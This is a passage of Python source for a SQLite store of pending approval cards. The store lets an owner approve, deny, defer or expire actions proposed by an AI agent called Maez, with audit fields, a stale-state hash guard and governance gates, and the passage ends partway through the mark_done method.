# Copyright © 2026 Rohit Ananthan
# Licensed under the GNU Affero General Public License v3.0 or later.
# See LICENSE for full text.
r"""
Maez Pending Cards Store — Session 11z Part 2, Step 9a.

The pending-cards store is the persistent queue of outstanding
approval cards. It lives ABOVE the conversation stream so the owner can
pivot mid-chat, ask Maez something else, come back an hour later,
and the card is still there waiting — with its original reasoning,
its audit verdict, and a fingerprint of the world as it was at
creation time so stale cards invalidate themselves instead of
running against a changed environment.

Design notes
────────────

1. Append-mostly. Cards are never deleted, only transitioned. The
   store is an audit-visible record of every action Maez proposed,
   whether it ran, whether the owner approved it, and why.

2. Status machine:

       open ──────┬───► approved ──► running ──► done
                  │                           └─► failed
                  ├───► denied
                  ├───► deferred ──► open (on reminder)
                  └───► expired  (state hash invalidation OR
                                  no reply for a very long time)

   The only legal in-place mutations are status transitions and
   defer counter increments. Everything else is set once at creation.

3. State hash is a precondition fingerprint. The caller provides an
   arbitrary dict at create time describing "things I care about in
   the world right now." The store hashes it. On approval, the
   caller provides a fresh version of the same dict, the store
   hashes it, and if the hashes differ the card self-expires and
   refuses to run. This catches the race where the owner says "approve
   in an hour" and something material changes in between.

4. Channel-agnostic. The card carries `channel` and
   `channel_message_id` but no channel-specific logic. A Telegram
   text renderer fills these in; a future voice renderer would fill
   them in differently; the store neither knows nor cares.

5. Separate from audit_log.db. The audit log is the immune-system
   memory of every audit call ever made (including ones that never
   became cards because they were Lane 0 or got deny'd outright).
   The pending cards store is the subset that became actual
   cards shown to the owner. Each card row has `audit_request_id`
   pointing to its audit-log ancestor for correlation.
"""

from __future__ import annotations
from collections.abc import Iterator
from contextlib import closing, contextmanager

import hashlib
import json
import os
import re
import secrets
import sqlite3
import time
from dataclasses import dataclass, field, asdict
from enum import Enum
from pathlib import Path
from typing import Any, Optional


def _default_pending_cards_path() -> Path:
    override = os.environ.get("MAEZ_PENDING_CARDS_PATH")
    if override:
        return Path(override)
    try:
        from core.paths import memory_dir as _memory_dir
        return _memory_dir() / "pending_cards.db"
    except Exception:
        return Path(__file__).resolve().parent.parent.parent / "memory" / "pending_cards.db"


DEFAULT_DB_PATH = _default_pending_cards_path()


# ------------------------------------------------------------------ #
#  Status enum                                                         #
# ------------------------------------------------------------------ #

class CardStatus(str, Enum):
    OPEN      = "open"
    DEFERRED  = "deferred"
    APPROVED  = "approved"
    BLOCKED   = "blocked"
    DENIED    = "denied"
    EXPIRED   = "expired"
    RUNNING   = "running"
    DONE      = "done"
    FAILED    = "failed"


# Statuses where the card is still awaiting the owner's decision
AWAITING_STATUSES = frozenset({CardStatus.OPEN.value, CardStatus.DEFERRED.value})
# Statuses where execution has been authorized
EXECUTING_STATUSES = frozenset({CardStatus.APPROVED.value, CardStatus.RUNNING.value})
# Terminal statuses — no more transitions allowed
TERMINAL_STATUSES = frozenset({
    CardStatus.BLOCKED.value,
    CardStatus.DENIED.value,
    CardStatus.EXPIRED.value,
    CardStatus.DONE.value,
    CardStatus.FAILED.value,
})


# ------------------------------------------------------------------ #
#  Schema                                                              #
# ------------------------------------------------------------------ #

_SCHEMA = """
CREATE TABLE IF NOT EXISTS pending_cards (
    id                      INTEGER PRIMARY KEY AUTOINCREMENT,
    request_id              TEXT    NOT NULL UNIQUE,
    created_at              REAL    NOT NULL,
    updated_at              REAL    NOT NULL,
    status                  TEXT    NOT NULL,

    action                  TEXT    NOT NULL,
    params_json             TEXT    NOT NULL,
    reason                  TEXT,
    plain_english           TEXT,
    proposed_action_summary TEXT,
    completed_action_summary TEXT,

    audit_decision          TEXT,
    audit_confidence        REAL,
    audit_reasoning         TEXT,
    audit_concerns_json     TEXT,
    audit_mitigations_json  TEXT,
    audit_summary           TEXT,
    audit_answers_json      TEXT,
    audit_request_id        TEXT,

    intent_category         TEXT,
    lane                    TEXT,

    state_hash              TEXT    NOT NULL,
    state_fields_json       TEXT,

    channel                 TEXT    NOT NULL,
    channel_message_id      TEXT,
    chat_id                 TEXT,
    user_id                 TEXT,

    remind_at               REAL,
    defer_reason            TEXT,
    defer_count             INTEGER NOT NULL DEFAULT 0,

    resolved_at             REAL,
    resolved_by_user_id     TEXT,
    resolved_via            TEXT,
    resolution_notes        TEXT,

    executed_at             REAL,
    execution_success       INTEGER,
    execution_output        TEXT,
    execution_error         TEXT,
    acquisition_queue_id    TEXT
);

CREATE INDEX IF NOT EXISTS idx_cards_status       ON pending_cards(status);
CREATE INDEX IF NOT EXISTS idx_cards_user         ON pending_cards(user_id);
CREATE INDEX IF NOT EXISTS idx_cards_remind_at    ON pending_cards(remind_at);
CREATE INDEX IF NOT EXISTS idx_cards_channel_msg  ON pending_cards(channel, channel_message_id);
"""


# ------------------------------------------------------------------ #
#  State hash                                                          #
# ------------------------------------------------------------------ #

def compute_state_hash(state_fields: dict | None) -> str:
    """Stable hash of a dict of precondition fields.

    The caller chooses what to include — cwd, target-file mtime, a
    systemd unit state, disk free bucket, whatever fits the action.
    The store just fingerprints it and compares later.
    """
    if not state_fields:
        return "empty"
    canonical = json.dumps(state_fields, sort_keys=True, default=str)
    return hashlib.sha256(canonical.encode("utf-8")).hexdigest()[:32]


# ------------------------------------------------------------------ #
#  CardRecord                                                          #
# ------------------------------------------------------------------ #

@dataclass
class CardRecord:
    request_id: str
    created_at: float
    updated_at: float
    status: str

    action: str
    params: dict
    reason: Optional[str] = None
    plain_english: Optional[str] = None
    proposed_action_summary: Optional[str] = None
    completed_action_summary: Optional[str] = None

    audit_decision: Optional[str] = None
    audit_confidence: float = 0.0
    audit_reasoning: str = ""
    audit_concerns: list = field(default_factory=list)
    audit_mitigations: list = field(default_factory=list)
    audit_summary: str = ""
    audit_answers: dict = field(default_factory=dict)
    audit_request_id: Optional[str] = None
    # Identity Spine V0: the execution root the card corroborates.
    execution_root_id: Optional[str] = None

    intent_category: Optional[str] = None
    lane: Optional[str] = None

    state_hash: str = "empty"
    state_fields: Optional[dict] = None

    channel: str = "telegram_text"
    channel_message_id: Optional[str] = None
    chat_id: Optional[str] = None
    user_id: Optional[str] = None

    remind_at: Optional[float] = None
    defer_reason: Optional[str] = None
    defer_count: int = 0

    resolved_at: Optional[float] = None
    resolved_by_user_id: Optional[str] = None
    resolved_via: Optional[str] = None
    resolution_notes: Optional[str] = None

    executed_at: Optional[float] = None
    execution_success: Optional[bool] = None
    execution_output: Optional[str] = None
    execution_error: Optional[str] = None
    acquisition_queue_id: Optional[str] = None

    def to_dict(self) -> dict:
        return asdict(self)

    def is_awaiting(self) -> bool:
        return self.status in AWAITING_STATUSES

    def is_terminal(self) -> bool:
        return self.status in TERMINAL_STATUSES


def _row_to_record(row: sqlite3.Row) -> CardRecord:
    def _loads(s: Optional[str], default):
        if not s:
            return default
        try:
            return json.loads(s)
        except Exception:
            return default

    return CardRecord(
        request_id=row["request_id"],
        created_at=row["created_at"],
        updated_at=row["updated_at"],
        status=row["status"],
        action=row["action"],
        params=_loads(row["params_json"], {}),
        reason=row["reason"],
        plain_english=row["plain_english"] if "plain_english" in row.keys() else None,
        proposed_action_summary=(
            row["proposed_action_summary"]
            if "proposed_action_summary" in row.keys()
            else None
        ),
        completed_action_summary=(
            row["completed_action_summary"]
            if "completed_action_summary" in row.keys()
            else None
        ),
        audit_decision=row["audit_decision"],
        audit_confidence=row["audit_confidence"] or 0.0,
        audit_reasoning=row["audit_reasoning"] or "",
        audit_concerns=_loads(row["audit_concerns_json"], []),
        audit_mitigations=_loads(row["audit_mitigations_json"], []),
        audit_summary=row["audit_summary"] or "",
        audit_answers=_loads(row["audit_answers_json"], {}),
        audit_request_id=row["audit_request_id"],
        execution_root_id=(row["execution_root_id"] if "execution_root_id" in row.keys() else None),
        intent_category=row["intent_category"],
        lane=row["lane"],
        state_hash=row["state_hash"],
        state_fields=_loads(row["state_fields_json"], None),
        channel=row["channel"],
        channel_message_id=row["channel_message_id"],
        chat_id=row["chat_id"],
        user_id=row["user_id"],
        remind_at=row["remind_at"],
        defer_reason=row["defer_reason"],
        defer_count=row["defer_count"] or 0,
        resolved_at=row["resolved_at"],
        resolved_by_user_id=row["resolved_by_user_id"],
        resolved_via=row["resolved_via"],
        resolution_notes=row["resolution_notes"],
        executed_at=row["executed_at"],
        execution_success=(bool(row["execution_success"]) if row["execution_success"] is not None else None),
        execution_output=row["execution_output"],
        execution_error=row["execution_error"],
        acquisition_queue_id=row["acquisition_queue_id"],
    )


# ------------------------------------------------------------------ #
#  PendingCardStore                                                    #
# ------------------------------------------------------------------ #

class CardStoreError(RuntimeError):
    pass


class S7CardTransitionRefused(CardStoreError):
    """The S7 transition predicate evaluated normally and denied the grant."""


_COMPLETED_SUMMARY_RE = re.compile(
    r"^\s*(?:"
    r"created|wrote|sent|deleted|marked|removed|completed|done|finished|"
    r"installed|updated|changed|modified|renamed|moved|copied|saved"
    r")\b",
    re.IGNORECASE,
)


def _normalize_optional_summary(summary: Optional[str]) -> Optional[str]:
    if summary is None:
        return None
    text = str(summary).strip()
    return text or None


def _validate_proposed_action_summary(summary: Optional[str]) -> None:
    """Pending cards must describe proposed action, not completed events."""
    if summary is None:
        return
    if _COMPLETED_SUMMARY_RE.search(summary):
        raise CardStoreError(
            "proposed_action_summary must describe a proposed action, "
            "not a completed event",
        )


def _s7_guarded_work_class(action: str, params: dict | None) -> bool:
    """Return True when S7 says a card needs artifact-backed approval."""
    try:
        from core.evolution.want_pursuit_bridge import TERMINAL_PROPOSAL_ACTION

        if action == TERMINAL_PROPOSAL_ACTION:
            return False
    except Exception:
        pass
    try:
        from core.governance import operator_user_boundary as s7

        work_class = s7.derive_work_class(action=action, params=params or {})
        return work_class in s7.GUARDED_WORK_CLASSES
    except Exception:
        return True


class PendingCardStore:
    """SQLite-backed store of outstanding approval cards."""

    def __init__(self, db_path: Path | str | None = None):
        self.db_path = Path(db_path) if db_path else DEFAULT_DB_PATH
        self.db_path.parent.mkdir(parents=True, exist_ok=True)
        with closing(sqlite3.connect(self.db_path)) as conn, conn:
            conn.executescript(_SCHEMA)
            if "acquisition_queue_id" not in {r[1] for r in conn.execute("PRAGMA table_info(pending_cards)")}:
                conn.execute("ALTER TABLE pending_cards ADD COLUMN acquisition_queue_id TEXT")
            try:
                conn.execute("ALTER TABLE pending_cards ADD COLUMN plain_english TEXT")
            except Exception:
                pass  # column already exists
            try:
                conn.execute(
                    "ALTER TABLE pending_cards ADD COLUMN proposed_action_summary TEXT"
                )
            except Exception:
                pass  # column already exists
            try:
                conn.execute(
                    "ALTER TABLE pending_cards ADD COLUMN completed_action_summary TEXT"
                )
            except Exception:
                pass  # column already exists
            try:
                conn.execute("ALTER TABLE pending_cards ADD COLUMN execution_root_id TEXT")
            except Exception:
                pass  # column already exists

    @contextmanager
    def _conn(self) -> Iterator[sqlite3.Connection]:
        conn = sqlite3.connect(self.db_path)
        conn.row_factory = sqlite3.Row
        try:
            with conn:  # transaction: commit on success / rollback on error
                yield conn
        finally:
            conn.close()

    # -------------------------------------------------------------- #
    #  Create                                                         #
    # -------------------------------------------------------------- #

    def create_card(
        self,
        *,
        action: str,
        params: dict,
        reason: Optional[str] = None,
        plain_english: Optional[str] = None,
        proposed_action_summary: Optional[str] = None,
        completed_action_summary: Optional[str] = None,
        audit_verdict: Any = None,
        audit_request_id: Optional[str] = None,
        classification: Any = None,
        state_fields: Optional[dict] = None,
        channel: str = "telegram_text",
        chat_id: Optional[str] = None,
        user_id: Optional[str] = None,
        execution_root_id: Optional[str] = None,
    ) -> CardRecord:
        # Both the direct D20 producers and the decision pipeline land here.
        # Validate BEFORE superseding a good pending card in this chat.
        if action in {"capability.acquire", "integration.review_plan"}:
            from core.infra.capability_scope import card_scope
            try:
                _, state_fields = card_scope(action, params, cards_path=self.db_path)
            except ValueError as exc:
                raise CardStoreError(str(exc)) from exc
        request_id = secrets.token_hex(12)
        now = time.time()
        state_hash = compute_state_hash(state_fields)
        proposed_action_summary = _normalize_optional_summary(
            proposed_action_summary
        )
        plain_english = _normalize_optional_summary(plain_english)
        completed_action_summary = _normalize_optional_summary(
            completed_action_summary
        )
        if proposed_action_summary is None:
            proposed_action_summary = plain_english
        _validate_proposed_action_summary(proposed_action_summary)
        if completed_action_summary is not None:
            raise CardStoreError(
                "completed_action_summary can only be set when a card finishes"
            )
        # plain_english is a legacy input alias. New records write the
        # purpose-specific proposed_action_summary field instead.
        plain_english = None

        # Pull classification
        if classification is None:
            intent_category = None
            lane = None
        elif isinstance(classification, dict):
            ic = classification.get("intent_category")
            intent_category = getattr(ic, "value", str(ic)) if ic is not None else None
            lane = classification.get("lane")
        else:
            ic = getattr(classification, "intent_category", None)
            intent_category = getattr(ic, "value", str(ic)) if ic is not None else None
            lane = getattr(classification, "lane", None)
        if lane is not None:
            lane = str(lane)

        # Pull verdict
        if audit_verdict is None:
            audit_decision = None
            audit_confidence = 0.0
            audit_reasoning = ""
            concerns = []
            mitigations = []
            summary = ""
            answers = {}
        else:
            dec_val = getattr(audit_verdict, "decision", None)
            audit_decision = getattr(dec_val, "value", str(dec_val)) if dec_val is not None else None
            audit_confidence = float(getattr(audit_verdict, "confidence", 0.0) or 0.0)
            audit_reasoning = str(getattr(audit_verdict, "reasoning", "") or "")
            concerns = list(getattr(audit_verdict, "concerns", []) or [])
            mitigations = list(getattr(audit_verdict, "mitigations", []) or [])
            summary = str(getattr(audit_verdict, "summary", "") or "")
            answers = dict(getattr(audit_verdict, "answers", {}) or {})

        with self._conn() as conn:
            # T1.1: supersession and INSERT are one SQLite write
            # transaction. BEGIN IMMEDIATE serializes concurrent
            # same-chat creators before either can observe/insert,
            # closing the old SELECT -> expire() -> INSERT race.
            conn.execute("BEGIN IMMEDIATE")
            if chat_id:
                conn.execute(
                    """
                    UPDATE pending_cards
                    SET status = ?,
                        updated_at = ?,
                        resolved_at = ?,
                        resolved_via = ?,
                        resolution_notes = ?
                    WHERE chat_id = ?
                      AND status IN (?, ?)
                    """,
                    (
                        CardStatus.EXPIRED.value,
                        now,
                        now,
                        "system",
                        "superseded by new proposal in same chat",
                        chat_id,
                        CardStatus.OPEN.value,
                        CardStatus.DEFERRED.value,
                    ),
                )
            conn.execute(
                """
                INSERT INTO pending_cards (
                    request_id, created_at, updated_at, status,
                    action, params_json, reason, plain_english,
                    proposed_action_summary, completed_action_summary,
                    audit_decision, audit_confidence, audit_reasoning,
                    audit_concerns_json, audit_mitigations_json,
                    audit_summary, audit_answers_json, audit_request_id,
                    intent_category, lane,
                    state_hash, state_fields_json,
                    channel, channel_message_id, chat_id, user_id,
                    remind_at, defer_reason, defer_count, execution_root_id
                ) VALUES (
                    ?, ?, ?, ?,
                    ?, ?, ?, ?, ?, ?,
                    ?, ?, ?,
                    ?, ?,
                    ?, ?, ?,
                    ?, ?,
                    ?, ?,
                    ?, NULL, ?, ?,
                    NULL, NULL, 0, ?
                )
                """,
                (
                    request_id, now, now, CardStatus.OPEN.value,
                    action,
                    json.dumps(params or {}),
                    reason,
                    plain_english,
                    proposed_action_summary,
                    None,
                    audit_decision, audit_confidence, audit_reasoning,
                    json.dumps(concerns), json.dumps(mitigations),
                    summary, json.dumps(answers), audit_request_id,
                    intent_category, lane,
                    state_hash, json.dumps(state_fields) if state_fields else None,
                    channel, chat_id, user_id,
                    execution_root_id,
                ),
            )
        return self.get(request_id)  # type: ignore[return-value]

    # -------------------------------------------------------------- #
    #  Read                                                           #
    # -------------------------------------------------------------- #

    def get(self, request_id: str) -> Optional[CardRecord]:
        with self._conn() as conn:
            row = conn.execute(
                "SELECT * FROM pending_cards WHERE request_id = ?",
                (request_id,),
            ).fetchone()
        return _row_to_record(row) if row else None

    def has_card_for_chat(self, *, action: str, chat_id: str) -> bool:
        """Include decided and deferred cards so a restart never reissues a decision."""
        with self._conn() as conn:
            return conn.execute(
                "SELECT 1 FROM pending_cards WHERE action=? AND chat_id=? LIMIT 1",
                (action, chat_id),
            ).fetchone() is not None

    def get_open_for_user(self, user_id: str) -> list[CardRecord]:
        with self._conn() as conn:
            rows = conn.execute(
                """
                SELECT * FROM pending_cards
                WHERE user_id = ? AND status IN (?, ?)
                ORDER BY created_at ASC
                """,
                (user_id, CardStatus.OPEN.value, CardStatus.DEFERRED.value),
            ).fetchall()
        return [_row_to_record(r) for r in rows]

    def list_open_by_action(self, action: str) -> list[CardRecord]:
        """Awaiting cards with the given action."""
        with self._conn() as conn:
            rows = conn.execute(
                """
                SELECT * FROM pending_cards
                WHERE action = ? AND status IN (?, ?)
                ORDER BY created_at ASC
                """,
                (
                    action,
                    CardStatus.OPEN.value,
                    CardStatus.DEFERRED.value,
                ),
            ).fetchall()
        return [_row_to_record(r) for r in rows]

    def get_open_for_channel(self, channel: str, chat_id: Optional[str] = None) -> list[CardRecord]:
        with self._conn() as conn:
            if chat_id is None:
                rows = conn.execute(
                    """
                    SELECT * FROM pending_cards
                    WHERE channel = ? AND status IN (?, ?)
                    ORDER BY created_at ASC
                    """,
                    (channel, CardStatus.OPEN.value, CardStatus.DEFERRED.value),
                ).fetchall()
            else:
                rows = conn.execute(
                    """
                    SELECT * FROM pending_cards
                    WHERE channel = ? AND chat_id = ? AND status IN (?, ?)
                    ORDER BY created_at ASC
                    """,
                    (channel, chat_id, CardStatus.OPEN.value, CardStatus.DEFERRED.value),
                ).fetchall()
        return [_row_to_record(r) for r in rows]

    def get_by_message(self, channel: str, channel_message_id: str) -> Optional[CardRecord]:
        with self._conn() as conn:
            row = conn.execute(
                "SELECT * FROM pending_cards WHERE channel = ? AND channel_message_id = ?",
                (channel, channel_message_id),
            ).fetchone()
        return _row_to_record(row) if row else None

    def recent_activity_for_chat(
        self,
        channel: str,
        chat_id: str,
        since_seconds: float = 600.0,
        limit: int = 8,
    ) -> list[CardRecord]:
        """Return recently-resolved (or currently-open) cards in this chat,
        ordered oldest → newest. Used by telegram_voice to inject a
        'what your body just did' block into the reply context so Maez
        can answer follow-up questions grounded in real state instead of
        forgetting that a card resolved 60 seconds ago.

        Includes: open + resolved states (done, failed, denied, expired).
        Excludes: cards older than `since_seconds` to keep the block small
        and relevant. The caller is responsible for formatting.
        """
        cutoff = time.time() - since_seconds
        with self._conn() as conn:
            rows = conn.execute(
                """
                SELECT * FROM pending_cards
                WHERE channel = ? AND chat_id = ?
                  AND (
                    (resolved_at IS NOT NULL AND resolved_at >= ?)
                    OR (status = ? AND created_at >= ?)
                  )
                ORDER BY COALESCE(resolved_at, created_at) ASC
                LIMIT ?
                """,
                (
                    channel,
                    chat_id,
                    cutoff,
                    CardStatus.OPEN.value,
                    cutoff,
                    int(limit),
                ),
            ).fetchall()
        return [_row_to_record(r) for r in rows]

    def find_due_reminders(self, now: Optional[float] = None) -> list[CardRecord]:
        now = now if now is not None else time.time()
        with self._conn() as conn:
            rows = conn.execute(
                """
                SELECT * FROM pending_cards
                WHERE status = ? AND remind_at IS NOT NULL AND remind_at <= ?
                ORDER BY remind_at ASC
                """,
                (CardStatus.DEFERRED.value, now),
            ).fetchall()
        return [_row_to_record(r) for r in rows]

    # -------------------------------------------------------------- #
    #  Transitions                                                    #
    # -------------------------------------------------------------- #

    def _transition(
        self,
        request_id: str,
        new_status: str,
        *,
        allow_from: set[str],
        extras: Optional[dict] = None,
        frontier_preview: tuple[str, str] | None = None,
    ) -> CardRecord:
        extras = extras or {}
        now = time.time()
        with self._conn() as conn:
            set_clauses = ["status = ?", "updated_at = ?"]
            args: list[Any] = [new_status, now]
            for k, v in extras.items():
                set_clauses.append(f"{k} = ?")
                args.append(v)
            args.append(request_id)
            allowed_statuses = tuple(sorted(allow_from))
            placeholders = ", ".join("?" for _ in allowed_statuses)
            args.extend(allowed_statuses)
            custody = ""
            if frontier_preview is not None:
                custody = (" AND state_hash = ? AND channel_message_id = ?"
                           " AND json_extract(params_json, '$.expires_at') > ?")
                args.extend((*frontier_preview,now))
            cursor = conn.execute(
                f"""
                UPDATE pending_cards
                SET {', '.join(set_clauses)}
                WHERE request_id = ? AND status IN ({placeholders}){custody}
                """,
                args,
            )
            if cursor.rowcount != 1:
                row = conn.execute(
                    "SELECT status FROM pending_cards WHERE request_id = ?",
                    (request_id,),
                ).fetchone()
                if row is None:
                    raise CardStoreError(f"no such card: {request_id}")
                raise CardStoreError(
                    f"cannot transition {request_id} from {row['status']} to {new_status}"
                )
        card = self.get(request_id)
        if card is None:
            raise CardStoreError(f"card disappeared mid-transition: {request_id}")
        return card

    def recent_frontier_cards(self, scope, *, now, pending_only=False):
        """Bounded lookup of exact-scope live cards. The caller is owner-gated."""
        with self._conn() as conn:
            rows = conn.execute(
                """SELECT * FROM pending_cards
                   WHERE action = 'source.consume_metered'
                     AND json_extract(params_json, '$.operation') = 'frontier_investigate'
                     AND json_extract(state_fields_json, '$.exact_request.scope') = ?
                     AND json_extract(params_json, '$.expires_at') > ?
                     AND (? = 0 OR status IN ('open', 'deferred'))
                   ORDER BY created_at DESC, request_id DESC LIMIT 6""",
                (scope,now,int(pending_only)),
            ).fetchall()
        return [_row_to_record(row) for row in rows]

    def set_frontier_preview(self, request_id, state_hash, receipt, *, now):
        with self._conn() as conn:
            row = conn.execute(
                """UPDATE pending_cards SET channel_message_id = ?, updated_at = ?
                   WHERE request_id = ? AND state_hash = ? AND status IN ('open', 'deferred')
                     AND action = 'source.consume_metered'
                     AND json_extract(params_json, '$.operation') = 'frontier_investigate'
                     AND json_extract(params_json, '$.expires_at') > ?""",
                (receipt,now,request_id,state_hash,now),
            )
            if row.rowcount!=1:
                raise CardStoreError("frontier preview no longer current")

    def claim_frontier_forward(self, request_id, state_hash, preview, *, now):
        """Consume the adapter slot once on the already-spent RUNNING card."""
        with self._conn() as conn:
            row = conn.execute(
                """UPDATE pending_cards SET execution_output = 'frontier_forward_claimed'
                   WHERE request_id = ? AND state_hash = ? AND channel_message_id = ?
                     AND status = 'running' AND execution_output IS NULL
                     AND action = 'source.consume_metered'
                     AND json_extract(params_json, '$.operation') = 'frontier_investigate'
                     AND json_extract(params_json, '$.expires_at') > ?""",
                (request_id,state_hash,preview,now),
            )
            return row.rowcount==1

    def revoke_frontier_scope(self, scope, *, now):
        """Block pending or unclaimed work in one exact frontier generation."""
        if type(scope) is not str or not re.fullmatch(r"[0-9a-f]{64}", scope):
            raise ValueError("exact frontier scope required")
        with self._conn() as conn:
            row = conn.execute(
                """UPDATE pending_cards
                   SET status = 'blocked', updated_at = ?, execution_error = 'frontier_scope_revoked'
                   WHERE action = 'source.consume_metered'
                     AND json_extract(params_json, '$.operation') = 'frontier_investigate'
                     AND json_extract(state_fields_json, '$.exact_request.scope') = ?
                     AND status IN ('open', 'deferred', 'approved', 'running')
                     AND execution_output IS NULL""",
                (now, scope),
            )
            return row.rowcount

    def attach_channel_message(self, request_id: str, channel_message_id: str) -> CardRecord:
        """Called by the renderer after the card has been posted to its
        channel, so future reactions/replies can look the card up by
        its channel message id."""
        with self._conn() as conn:
            conn.execute(
                "UPDATE pending_cards SET channel_message_id = ?, updated_at = ? WHERE request_id = ?",
                (channel_message_id, time.time(), request_id),
            )
        return self.get(request_id)  # type: ignore[return-value]

    def defer(
        self,
        request_id: str,
        *,
        remind_at: Optional[float],
        reason: Optional[str] = None,
        user_id: Optional[str] = None,
    ) -> CardRecord:
        card = self.get(request_id)
        if card is None:
            raise CardStoreError(f"no such card: {request_id}")
        defer_count = (card.defer_count or 0) + 1
        return self._transition(
            request_id,
            CardStatus.DEFERRED.value,
            allow_from={CardStatus.OPEN.value, CardStatus.DEFERRED.value},
            extras={
                "remind_at": remind_at,
                "defer_reason": reason,
                "defer_count": defer_count,
            },
        )

    def re_open(self, request_id: str) -> CardRecord:
        """Move a deferred card back to OPEN when its reminder fires
        and is re-presented."""
        return self._transition(
            request_id,
            CardStatus.OPEN.value,
            allow_from={CardStatus.DEFERRED.value},
            extras={"remind_at": None},
        )

    def approve(
        self,
        request_id: str,
        *,
        user_id: Optional[str],
        via: str,
        notes: Optional[str] = None,
        current_state_fields: Optional[dict] = None,
        s7_authorized: bool = False,
        s7_artifact_id: Optional[str] = None,
        frontier_preview_id: str | None = None,
    ) -> CardRecord:
        """Approve a card. If current_state_fields is provided and its
        hash differs from the card's original state_hash, the card is
        EXPIRED instead of approved — this is the stale-world guard.

        Cards with state_hash == "empty" (the sentinel default from
        CardRecord's dataclass field) were never bound to a state
        manifest at creation — wondering-cycle probes and some
        cockpit-queued actions fall in this bucket. Treating them as
        state-sensitive produces noisy "was empty, now <hash>" user
        messages on every approval even though nothing actually
        changed. Skip the guard for this case: the creator declined
        to bind state, so the approval shouldn't be invalidated by
        state drift.
        """
        card = self.get(request_id)
        if card is None:
            raise CardStoreError(f"no such card: {request_id}")

        frontier_preview = None
        if card.action=="source.consume_metered" and card.params.get("operation")=="frontier_investigate":
            if (via!="frontier_cockpit_review" or type(frontier_preview_id) is not str
                    or not re.fullmatch(r"frontier-preview:[0-9a-f]{64}",frontier_preview_id)
                    or frontier_preview_id!=card.channel_message_id
                    or current_state_fields is None):
                raise CardStoreError("frontier approval requires exact preview receipt")
            frontier_preview = (card.state_hash,frontier_preview_id)
        elif frontier_preview_id is not None:
            raise CardStoreError("frontier preview cannot approve another operation")

        if _s7_guarded_work_class(card.action, card.params):
            del s7_authorized, s7_artifact_id
            raise CardStoreError(
                "S7 guarded card cannot be approved without consumed S7 execution grant",
            )

        if current_state_fields is not None and card.state_hash != "empty":
            now_hash = compute_state_hash(current_state_fields)
            if now_hash != card.state_hash:
                return self._transition(
                    request_id,
                    CardStatus.EXPIRED.value,
                    allow_from={CardStatus.OPEN.value, CardStatus.DEFERRED.value},
                    frontier_preview=frontier_preview,
                    extras={
                        "resolved_at": time.time(),
                        "resolved_by_user_id": user_id,
                        "resolved_via": via,
                        "resolution_notes": f"state hash changed: was {card.state_hash}, now {now_hash}",
                    },
                )

        return self._transition(
            request_id,
            CardStatus.APPROVED.value,
            allow_from={CardStatus.OPEN.value, CardStatus.DEFERRED.value},
            frontier_preview=frontier_preview,
            extras={
                "resolved_at": time.time(),
                "resolved_by_user_id": user_id,
                "resolved_via": via,
                "resolution_notes": notes,
            },
        )

    def approve_and_mark_running(
        self,
        request_id: str,
        *,
        user_id: Optional[str],
        via: str,
        notes: Optional[str] = None,
        current_state_fields: Optional[dict] = None,
        s7_artifact_id: Optional[str] = None,
        s7_verified_for_transition: bool = False,
        s7_execution_grant: object = None,
        s7_execution_params: Optional[dict] = None,
    ) -> CardRecord:
        """Approve a guarded S7 card and enter RUNNING in one store transition."""
        card = self.get(request_id)
        if card is None:
            raise CardStoreError(f"no such card: {request_id}")
        if not _s7_guarded_work_class(card.action, card.params):
            raise CardStoreError("approve_and_mark_running is only for S7 guarded cards")
        del s7_verified_for_transition
        from core.governance import operator_user_boundary as s7

        authorized = s7.execution_grant_authorizes_card_transition(
            s7_execution_grant,
            request_id=request_id,
            action=card.action,
            params=s7_execution_params if s7_execution_params is not None else card.params,
            artifact_id=s7_artifact_id,
        )
        if not authorized:
            raise S7CardTransitionRefused(
                "S7 guarded card cannot run without consumed S7 execution grant"
            )

        if current_state_fields is not None and card.state_hash != "empty":
            now_hash = compute_state_hash(current_state_fields)
            if now_hash != card.state_hash:
                return self._transition(
                    request_id,
                    CardStatus.EXPIRED.value,
                    allow_from={CardStatus.OPEN.value, CardStatus.DEFERRED.value},
                    extras={
                        "resolved_at": time.time(),
                        "resolved_by_user_id": user_id,
                        "resolved_via": via,
                        "resolution_notes": f"state hash changed: was {card.state_hash}, now {now_hash}",
                    },
                )

        now = time.time()
        return self._transition(
            request_id,
            CardStatus.RUNNING.value,
            allow_from={CardStatus.OPEN.value, CardStatus.DEFERRED.value},
            extras={
                "updated_at": now,
                "resolved_at": now,
                "resolved_by_user_id": user_id,
                "resolved_via": via,
                "resolution_notes": notes,
                "executed_at": now,
            },
        )

    def deny(
        self,
        request_id: str,
        *,
        user_id: Optional[str],
        via: str,
        notes: Optional[str] = None,
        frontier_preview: tuple[str, str] | None = None,
    ) -> CardRecord:
        return self._transition(
            request_id,
            CardStatus.DENIED.value,
            allow_from={CardStatus.OPEN.value, CardStatus.DEFERRED.value},
            frontier_preview=frontier_preview,
            extras={
                "resolved_at": time.time(),
                "resolved_by_user_id": user_id,
                "resolved_via": via,
                "resolution_notes": notes,
            },
        )

    def expire(self, request_id: str, reason: str) -> CardRecord:
        return self._transition(
            request_id,
            CardStatus.EXPIRED.value,
            allow_from={CardStatus.OPEN.value, CardStatus.DEFERRED.value},
            extras={
                "resolved_at": time.time(),
                "resolved_via": "system",
                "resolution_notes": reason,
            },
        )

    def block(
        self,
        request_id: str,
        reason: str,
        *,
        approving_user_id: Optional[str] = None,
        via: str = "s7",
    ) -> CardRecord:
        """Block a card at the S7 gate (or, with via="lineage", for lacking a
        lineage root — R5b; the default keeps every S7 caller unchanged).

        `approving_user_id` records that this block was reached BECAUSE
        the owner said yes. The S7 execution check runs before approve()
        does, so a card blocked after a real approval never reached the
        APPROVED state and the store used to lose the approval entirely
        — leaving no way for a receipt to tell "you approved and S7
        declined" from "this could never have been approved at all".
        Both were rendered with the same words. Record the event that
        actually happened.
        """
        extras = {
            "resolved_at": time.time(),
            "resolved_via": via,
            "resolution_notes": reason,
        }
        if approving_user_id:
            extras["resolved_by_user_id"] = approving_user_id
        return self._transition(
            request_id,
            CardStatus.BLOCKED.value,
            allow_from={
                CardStatus.OPEN.value,
                CardStatus.DEFERRED.value,
                CardStatus.APPROVED.value,
                CardStatus.RUNNING.value,
            },
            extras=extras,
        )

    def mark_running(self, request_id: str) -> CardRecord:
        return self._transition(
            request_id,
            CardStatus.RUNNING.value,
            allow_from={CardStatus.APPROVED.value},
            extras={"executed_at": time.time()},
        )

    def mark_done(
        self,
        request_id: str,
        output: str = "",
        completed_action_summary: Optional[str] = None,
    ) -> CardRecord:
        completed_action_summary = _normalize_optional_summary(
